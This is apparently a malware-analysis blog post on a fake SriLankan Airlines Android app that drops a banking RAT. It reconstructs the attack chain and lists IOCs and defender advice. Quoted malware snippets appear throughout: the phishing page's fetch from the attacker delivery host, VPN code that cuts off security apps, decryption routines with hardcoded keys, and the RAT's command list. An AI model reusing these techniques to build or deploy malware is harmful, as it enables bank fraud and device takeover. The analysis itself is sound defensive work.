---
title: "Boarding Pass to Nowhere - Unpacking the Fake SriLankan Airlines Banking RAT"
date: 2026-12-31 17:00:00 +0530
categories: [DFIR,  Malware Analysis]
tags: [DFIR,  Malware Analysis]
pin: false
math: true
mermaid: true
image:
  path: /assets/img/slapp.png
  alt: Inside a srilankan fake apk attack
---

A fake SriLankan Airlines app has been going around Sri Lanka since early 2026. The police warned about it, the airline warned about it, and it is still active on the last day of the year. When I got hold of a fresh `SriLankan.apk`, only 2 of 70 engines on VirusTotal flagged it. That was reason enough to open it up.

What looked like one small app turned out to be three layers: a dropper that abuses the Android VPN feature, a native packer with its own key scheme, and a full banking RAT at the bottom. In this post I walk through every layer the way I worked through it, including how to recover the C2 without ever running the sample.

Credit where it is due: an independent researcher published [a detailed teardown of an earlier version](https://ebadfd.tech/blog/srilanka-airlines-phishing-rat-teardown) in March 2026. That work helped me link this new build to the same campaign. My goal here is to show what changed, and to give defenders something that survives the next rebuild.

<img src="/assets/img/phish.png" alt="" />

## THE MALWARE

### SriLankan.apk

The lure is simple. The victim is sent to a page that looks like the airline and is told to download "the app". According to [the police warning in April](https://adaderana.lk/news/121632), scammers contact people over WhatsApp, pose as airline staff, and use the app to get remote access to the phone.

The app has nothing to do with the airline. It is a dropper, and what it drops is a remote access trojan built for bank fraud.

## ATTACK CHAIN

<img src="/assets/img/slchain.gif" alt="" />

## The Page That Isn't There

If you open the source of the phishing page, there is almost nothing in it. Some random `<meta>` tags, an empty `<div>`, and this:

```javascript
fetch('hxxps://srilankan.zhsngo[.]cc/x/page')
    .then(response => response.text())
    .then(encodedContent => {
        const decodedContent = atob(encodedContent);
        const decodedText = decodeURIComponent(escape(decodedContent));
        document.getElementById('content').innerHTML = decodedText;
    })
    .catch(error => {
        console.error('获取数据失败:', error);
    });
```

The real page arrives as Base64 from `/x/page` and is put together in the browser. A simple scanner that only reads the first response never sees the airline branding. The random meta tags are junk that changes how the page looks to fingerprinting, and `noindex,nofollow` keeps it out of search engines.

The error message is Chinese for "failed to get data". Keep that in mind, because it is not the last time we see it.

<img src="/assets/img/sl11.png" alt="" />

## Twenty One Slices of Malware

After decoding, the page is a copy of the airline's branding with a "DOWNLOAD THE APP" button. iPhone users only get an alert saying "The system is being upgraded", so this campaign wants Android users only.

If the page detects that it is running inside an in-app browser, it uses an `intent://` link to reopen itself in Chrome.

The download itself is the clever part. The page does not link to an APK. It requests it in 1 MB pieces, six at a time, using a **custom header**:

```javascript
xhr.open("GET", url, true)
xhr.setRequestHeader(
    "rangex",
    `bytes=${start}-${i === loadedList.length - 1 ? "" : end}`
)
```

Then it joins the pieces in memory and saves them as a blob. What happens if you open the download URL directly, without that header?

```json
{"error":"The slice must be passed as 11"}
```

<img src="/assets/img/sl2.png" alt="" />

The blob trick also leaves a forensic mark. Windows recorded only the root of the site as the source:

<img src="/assets/img/sl3.png" alt="" />

There is no `.apk` path in there, but it is still solid evidence of where the file came from.

## First Look at the APK

```text
File    SriLankan.apk
Size    21,738,237 bytes
SHA256  da4fadb7852183d18ecaa5c0258eaf804ef7d9442f8bc6628982ac9e7673eac9
```

The archive has only 11 files, and they tell the story on their own:

```text
21662428  assets/59982f627f796e6966eafd40794c80cb
   60372  classes.dex
   10056  AndroidManifest.xml/..png
    9392  AndroidManifest.xml
    1800  resources.arsc
    1524  META-INF/ZOOM.RSA
    1061  assets/202612311611_VFixed5
     772  /AndroidManifest.xml///.xml
     112  resources.arsc////.xml
```

A 60 KB `classes.dex` next to a 21 MB asset with entropy of 8.000 means one thing: the real payload is encrypted inside.

The strange names like `AndroidManifest.xml/..png` look designed to confuse extraction tools. The manifest itself is damaged on purpose too. Androguard could not read the package name or a single permission, because the attributes are padded with invalid types. Plain `strings` on the binary manifest still gave me what I needed:

```text
android.permission.INTERNET
android.permission.REQUEST_INSTALL_PACKAGES
android.permission.WRITE_EXTERNAL_STORAGE
android.permission.BIND_VPN_SERVICE
com.csoha.cwxdb
org.qiphc.yhfco
```

An "airline app" that installs other packages and runs a VPN service. Interesting choice.

## A VPN That Protects Nobody

The dropper shows a "New version available" box and asks the victim to allow VPN access before updating. The dialogs exist in several languages, including English, Spanish, Indonesian, Thai, Vietnamese and Chinese, and all of them are stored encrypted.

The VPN service holds a list of five encrypted values. The key is just the SHA-256 of a hardcoded string:

```python
import base64, hashlib
from Crypto.Cipher import AES

key = hashlib.sha256(b"vpn-installer|2026|allowlist|runtime|v1").digest()

def dec(iv_hex, b64):
    p = AES.new(key, AES.MODE_CBC, bytes.fromhex(iv_hex)).decrypt(base64.b64decode(b64))
    return p[:-p[-1]].decode()
```

Decrypted, the list is:

```text
com.android.vending
com.google.android.gms
com.google.android.odad
com.vivo.imanager
com.iqoo.secure
```

That is the Play Store, Google Play Services, another Google package, and the security apps on vivo and iQOO phones. The service sends the traffic of **only these apps** into a tunnel that goes nowhere:

```java
new VpnService.Builder(this)
    .addAddress("10.77.0.1", 32)
    .addRoute("0.0.0.0", 0)
    .addRoute("::", 0)
    ...
    .addAllowedApplication(str);
```

The developers even left their own description in the strings: "VPN enabled: only blocklisted apps are blocked".

The most likely reason is to cut Google Play Protect off from its cloud checks while the second stage is installed. The victim thinks they started a "secure VPN". What they really did was switch off the guard.

## Opening the First Box

With the guard blind, the dropper decrypts its big asset. The file starts with the magic `JGAPKENC`, followed by a version byte and a 12 byte nonce. It is AES-256-GCM, and the whole 21 byte header is used as additional authenticated data. The key sits in the code as Base64:

```java
final class PayloadConfig {
    private static String assetName = "59982f627f796e6966eafd40794c80cb";
    private static String encodedKey = "u8RYZ/RIkvM3JcwZab2/we2o4C+7I/+fYpc32R5UoZs=";
    private static String requiredPackage = "com.csoha.cwxdb";
}
```

So the first box opens with a few lines of Python:

```python
blob = open("asset.bin", "rb").read()
key  = base64.b64decode("u8RYZ/RIkvM3JcwZab2/we2o4C+7I/+fYpc32R5UoZs=")

c = AES.new(key, AES.MODE_GCM, nonce=blob[9:21])
c.update(blob[:21])
stage2 = c.decrypt_and_verify(blob[21:-16], blob[-16:])
```

The GCM tag verified, and out came a second APK. On the phone, the dropper writes it here and hands it to the system installer:

```text
Download/NetworkStressInstaller/payload-<unix time in ms>.apk
```

That number is a gift for responders. It tells you exactly when the RAT was dropped.

## The Second Box Has a Lock

The second APK, `com.csoha.cwxdb`, is where things get serious. Its manifest asks for 40+ permissions covering SMS, contacts, camera, microphone, location, overlays and screen capture, and it registers an accessibility service.

But jadx showed only junk classes and a loader called `com.yqsh.protector`. The real code was in `assets/protector/dexes.zip`, which is not a ZIP at all. It starts with `PDX1` and has an entropy of 8.0.

The key is not in the Java code this time. It is built inside `libprotector.so`, so I went to the disassembly and followed the references to strings like `xop-dex-v1` and `K_wrap slot empty`. The scheme looks like this:

1. A section called `.protwrap` holds a wrapped 16 byte key. XOR it with constants baked into the code to unwrap it.
2. That key decrypts another section, `.bitcode`, using RC4.
3. The decrypted section begins with `XOPKMASTER`, followed by **two halves of a master secret**. XOR them together to get the real one.
4. HKDF-SHA256 turns the master secret into separate keys. The salt is the SHA-256 of the app's signing certificate, and the info value is a label plus the package name.
5. The DEX key is AES-128-GCM.

In Python:

```python
mask   = bytes.fromhex("3b7c195ea2df48316c85ea27549b0fd6")
kwrap  = bytes(a ^ b for a, b in zip(protwrap[16:32], mask))
bc     = ARC4.new(kwrap).decrypt(bitcode)                     # 
master = bytes(a ^ b for a, b in zip(bc[0x10:0x30], bc[0x30:0x50]))

def hkdf(label, n):
    prk  = hmac.new(cert_sha256, master, hashlib.sha256).digest()
    info = label + package
    return hmac.new(prk, info + b"\x01", hashlib.sha256).digest()[:n]

dex_key = hkdf(b"xop-dex-v1", 16)
```

It is a nice design. Tying the key to the signing certificate means that if you resign the APK to patch it, decryption breaks. The weak point is that every input is still inside the APK, so nothing stops us from doing the same maths offline.

The packer also ships a `dex_hmac` value in its config file. My derived HMAC key matched it, which confirmed the whole chain before I even tried to decrypt. Three clean DEX files came out.

## Where Is the C2?

Now jadx shows the real application: `com.easy.remotechnology`. In `BuildConfig` there is this line:

```java
public static final String BaseAddress = "BGezKFZFgiBKlnraEFt4rg==";
```
<img src="/assets/img/sl4.png" alt="" />

If you search the code for a domain, you will not find it. This value goes through a function with the innocent name `doOutput()`:

```java
byte[] bytes = "h3@FuaKc".getBytes(charset);
SecretKey generateSecret = SecretKeyFactory.getInstance("DES")
        .generateSecret(new DESKeySpec(bytes));
Cipher cipher = Cipher.getInstance("DES");
cipher.init(2, generateSecret);
byte[] doFinal = cipher.doFinal(Base64.getDecoder().decode(str));
```

After AES-GCM, RC4 and HKDF, the most important secret in the whole sample is protected by single DES with a hardcoded key. Classic.

You can do this one in CyberChef:

<img src="/assets/img/sl5.png" alt="" />

And there it is:

```text
app.alsrk[.]top
```

A second value, `JsonStr`, decrypts the same way and holds the runtime settings. One of them is `"isNeedGrabPwd": true`. No comment needed.

<img src="/assets/img/sl6.png" alt="" />

## What the RAT Can Do

The app logs in to the C2, receives a token, and opens a WebSocket that stays connected:

```text
wss://app.alsrk[.]top/x/command?token=<TOKEN>&width=<W>&height=<H>
```

The token is given by the server after login or registration in the fake app, and the client treats it as expired after 7 days. Sending the screen size makes sense for an operator who needs taps to land in the right place.

Commands arrive in `SignalObserve`. jadx failed on the main dispatcher, so I read the bytecode directly. These are some of the roughly 90 commands:

<img src="/assets/img/sl7.png" alt="" />

```text
3 / 4        show / hide a black screen over the device
5            send an SMS from the victim's phone
7 / 8        start / stop the camera
15           open a fake bank dialog
19           get the list of installed apps
23           uninstall an app
53           get contacts
61           capture text from bank apps
71 / 72      open ID photo upload / face capture
79, 80, 81   fingerprint overlay window
89           request location
114 / 115    start / stop the microphone
123          clone an app
```

Put these together and you can see how the fraud could work. The operator covers the screen in black, drives the banking app through accessibility, reads the OTP from SMS, and has the face video ready if the bank asks for it.

The API endpoints match that picture:

<img src="/assets/img/sl8.png" alt="" />

```text
/x/login              session login
/x/user-bank-pwd      stolen bank passwords
/x/common-sms         SMS upload
/x/common-app         installed app list
/x/five/upload        face video, sent in chunks
```

### Who is it after?

The code names 28 banking and payment apps across 11 countries:

| Country | Apps |
|---|---|
| Thailand | Bangkok Bank, SCB, BAAC, CIMB Thai |
| Indonesia | BCA, Bank Mandiri (Livin), BNI (including wondr), BRI (BRImo)*, Flip |
| Vietnam | VietinBank, Vietcombank, Agribank, BIDV, VietBank, ZaloPay, VETC |
| Peru | BCP, BBVA Peru |
| Philippines | GCash, Maya, MabilisCash |
| South Africa | Nedbank, Capitec |
| Laos | BCEL One |
| Myanmar | KBZPay |
| Bangladesh | Dutch-Bangla Bank (Rocket) |
| Taiwan | CTBC Bank |
| India and others | Google Pay |

*The BRI entry uses the package name `com.brimo.setting`, which does not look like the official app, so I am less certain about that one.*

They are not all handled the same way. From the code I could see three approaches:

- **PIN and password capture** for apps such as Bangkok Bank, SCB, BAAC, CIMB Thai, VietinBank, BCP and BBVA (`PasswordCapture2`, `BankStrategy`).
- **Fake PIN windows** for BCA, Mandiri and BNI (`BcaInputPwdWindow`, `BmriInputPwdWindow`, `BniInputPwdWindow`).
- **A camera window styled for the target app**, most likely for face checks, for GCash, Maya, BIDV, Nedbank, Capitec, KBZPay, BCEL One and others (`CameraPreviewWindow`).

These banks are the targets, not the ones at fault. The malware abuses the phone, not a weakness in their apps.

I found **no Sri Lankan bank names** in the code. Do not relax because of that. The RAT also downloads a bank list from the server (`x/common-bank-list`), which I could not see, and accessibility plus screen capture works on any app. A build made for Sri Lanka is not here for Thai bank accounts.

### Hiding from the network team

The RAT resolves its C2 through DNS over HTTPS first, including `8.8.8.8` and `1.1.1.1`, and only falls back to normal DNS if that fails. Your DNS logs may show nothing. TLS SNI is a better place to look.

The operator can also change the C2 address remotely, and the new value is saved on the phone. When you examine a device, check the app's SharedPreferences for `BaseUrl` and `ControllerWsUrl`.

## Same Malware, New Hash

When I downloaded the file again, the hash was different. So I unpacked the second one and compared them.

| | Build 1 | Build 2 |
|---|---|---|
| **Built (UTC+5:30)** | 13:41 | 14:59 |
| **APK SHA256** | `da4fadb7...` | `2e025c1a...` |
| **Dropper package** | `org.qiphc.yhfco` | `net.vdcim.ikpme` |
| **RAT package** | `com.csoha.cwxdb` | `app.rhioa.ikrfe` |
| **Stage 2 key** | `u8RYZ/...` | `mxROf...` |
| **RAT code version** | `12270732` | `12270732` |
| **Dropper certificate** | `ea1ebc75...` | `ea1ebc75...` |
| **C2** | `app.alsrk[.]top` | `app.alsrk[.]top` |              


Out of 1,429 files in the second stage, **1,419 are identical**. The RAT was compiled once on 27 December. After that, an automated job keeps wrapping it with new package names, new keys and a new stage 2 certificate.

It does not look like a new build per visitor. The page has the exact file size written in it, and a download several minutes later still matched that size.

But the attackers forgot one thing. The **dropper signing certificate is the same in both builds**. That makes it a much better indicator than any file hash.

Hash blocking is useless here. Go after what does not change.

## One Key, Twenty Nine More

If the certificate never changes, it is worth asking who else is using it. I searched MalwareBazaar for its serial number, `DE79FFD59BABD45A`.

The result was **29 more APKs**, uploaded between 22 and 29 December 2026.

<img src="/assets/img/sl9.png" alt="" />

A few things stand out:

- Three of the newest samples are tagged **Gigabud**.
- Two more are tagged as an Android dropper. The other 24 have no family tag.
- 29 samples in 8 days fits the automated build system we already saw.

I have to be careful with this one. All 29 were uploaded by the same reporter, tags are added by people and can be wrong, and the dates show when the files were uploaded, not when they were built. I have also not unpacked these samples yet, so I cannot say if they are all SriLankan themed or if the same key signs fake apps for other countries.

Still, one certificate gave me more related samples than any file hash could. If you hunt for this campaign, start there. Thanks to `tajapps` for sharing the samples.

## Fingerprints on the Glass

What do we know about the people behind it?

- **Chinese language** in log messages, error strings and the phishing page.
- **UTC+8 build clock.** The stage 2 certificate was created at 08:11 UTC, and the files inside are stamped 16:11.
- **An automated build system.** Native libraries still contain `/var/jenkins_home/workspace/remoteEncrypt1/businessPlugins/`.
- **A build flavour named `LkAirline`**, so this version was made for Sri Lanka on purpose.
- **Shared infrastructure.** The crash reporting server `sentry.absu[.]cc` and a hardcoded streaming IP also appear in the March teardown.

This points to an organised, Chinese speaking group. It does **not** prove a country or a person. Language and clock settings can be faked.

Two warnings for anyone repeating this work. The libraries also contain paths like `/Users/bytedance/`, which come from the open source ShadowHook project and say nothing about the attacker. And the dropper certificate claims to belong to a company called "Zoom" in Shanghai. Anyone can type that into a certificate, so please do not accuse a real company because of it.

On the family name: the airline lures, the accessibility abuse, the screen streaming and the Southeast Asian bank focus fit public descriptions of **Gigabud**. I would call it likely, with less confidence.

## IOCs

**Domains**

- `srilankan.zhsngo[.]cc` (delivery)
- `app.alsrk[.]top` (C2)
- `sentry.absu[.]cc` (crash reporting)

**IPs** (hardcoded default stream servers, may be leftovers)

- `8.219.85[.]91:8888`
- `101.37.81[.]24`

**URLs**

- `hxxps://srilankan.zhsngo[.]cc/x/page`
- `hxxps://srilankan.zhsngo[.]cc/x/xc?name=SriLankan`
- `wss://app.alsrk[.]top/x/command?token=`

**SHA256, dropper**

- `da4fadb7852183d18ecaa5c0258eaf804ef7d9442f8bc6628982ac9e7673eac9`
- `2e025c1a42580ac7b77ddb28864b69a380ec655df8f00e3be5f8b4fa707534f3`

**SHA256, stage 2**

- `9e6378417ffcdf1305cf4420419e5ec593d10b094f19d82aad1912a0a5571ebc`
- `72da89c0a3e9249298a727a69278aca48b1c70f9520eccc2637b434e865a01cf`

**Dropper signing certificate SHA256** (same in both builds)

- `ea1ebc75df386cb2108ea0a2f6fad5e50fdf8b49834461cd60d4ff89ad5978d8`

**Packages** (change with every build)

- `org.qiphc.yhfco`, `net.vdcim.ikpme` (dropper)
- `com.csoha.cwxdb`, `app.rhioa.ikrfe` (RAT)

**On device**

- `Download/NetworkStressInstaller/payload-*.apk`

**Native library build IDs**

- `d001ca97c70bdaad2661d11721806eb4d5a8dff8`
- `5d8e95efa71597422a022e081eeeb67c8661b1a2`

**Keys**

- DES, C2 address: `h3@FuaKc`
- AES-CBC, app strings: key `YMVQZghumSzYUdse`, IV `3368677928648485`

## Conclusion

One tap on a fake airline page leads to a VPN that blinds Google's protection, a hidden second app, and an operator who can see and control the phone. The attackers put real effort into hiding it, with three layers of encryption and a new hash for every build. In the end the C2 was protected by single DES, and the signing certificate never changed.

If you defend a network or a bank:

- Block the domains, not the hashes.
- Alert on apps that combine a VPN service with package installation.
- Treat accessibility access given to an unknown app as a serious warning sign.

If you are a normal user:

- SriLankan Airlines [does not ask customers to download apps through WhatsApp, SMS or social media links](https://www.newswire.lk/2026/10/19/srilankan-airlines-warns-public-of-fake-mobile-app-scam/).
- If you installed this app, put the phone in flight mode, call your bank **from another device**, and change your passwords there. Keep the phone as evidence before you reset it.
- Report it to Sri Lanka CERT and the police.

Thanks to the author of the March teardown for sharing that work openly. It made this one easier.

Stay curious, and never install an airline from a chat message.

## 📬 Let’s Connect

- LinkedIn: [https://www.linkedin.com/in/chamindu-pushpika/](https://www.linkedin.com/in/chamindu-pushpika/)
- Blog: [https://cham1ndux.github.io](https://cham1ndux.github.io)
